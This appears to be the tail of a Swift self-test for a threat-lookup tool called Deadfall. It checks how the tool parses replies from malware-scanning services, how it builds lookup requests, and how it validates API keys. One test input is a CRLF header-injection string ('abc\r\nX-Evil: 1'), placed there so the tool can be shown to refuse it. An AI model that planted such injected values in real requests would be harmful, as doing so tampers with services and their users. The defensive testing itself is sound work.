            (said("metadefender", 200, #"{"scan_results":{"total_detected_avs":0,"total_avs":21}}"#), .good, "None of 21 engines flag it."),
            (said("metadefender", 404, ""), .unknown, "Never scanned there."),
            (said("metadefender", 401, #"{"error":{"code":401000}}"#), .failed, "MetaDefender rejected the key. Check it under Keys on the Threat database page."),
            (said("bazaar", 500, ""), .failed, "MalwareBazaar returned an error (500)."),
        ]
        for (a, tone, text) in replies { check(a.tone == tone && a.text == text, "\(a.source) reads its reply (\(a.text))") }
        check(Lookups.ready { _ in nil }.map(\.id) == ["circl", "otx"] && Lookups.ready { $0 == "malwarebazaar" ? "k" : nil }.count == 5
              && Lookups.ready { _ in "k" }.count == Lookups.services.count, "a service that needs a key is asked only once it has one")
        let sent = Lookups.request(Lookups.services.first { $0.id == "urlhaus" }!, fakeSha, key: "K1")
        check(sent.value(forHTTPHeaderField: "Auth-Key") == "K1" && sent.httpBody == Data("sha256_hash=\(fakeSha)".utf8)
              && Lookups.request(Lookups.services[0], fakeSha, key: nil).url?.absoluteString.hasSuffix("/sha256/\(fakeSha)") == true,
              "a lookup sends the fingerprint and the key, and nothing else")
        check(KeyRow.plausible("abc123_-.") && KeyRow.plausible("") && !KeyRow.plausible("abc 123") && !KeyRow.plausible("abc\r\nX-Evil: 1"),
              "a pasted key with a space or a line break is refused")
        let fox = ThreatDB.threatFoxHashes(Data(#"{"query_status":"ok","data":[{"ioc":"\#(fakeSha.uppercased())","ioc_type":"sha256_hash","malware_printable":"AMOS"},{"ioc":"evil.example","ioc_type":"domain"},{"ioc":"abc","ioc_type":"sha256_hash"}]}"#.utf8))
        check(fox.map(\.sha) == [fakeSha] && fox.first?.name == "AMOS" && Store.sources["ThreatFox"] != nil,
              "ThreatFox's file hashes are kept, and its addresses and broken hashes aren't")

        if failures.isEmpty { print("Deadfall selftest: all checks passed (\(first.count) findings in fixtures)") }
        for f in failures { print("FAIL: \(f)") }
        return failures.isEmpty ? 0 : 1
    }
}
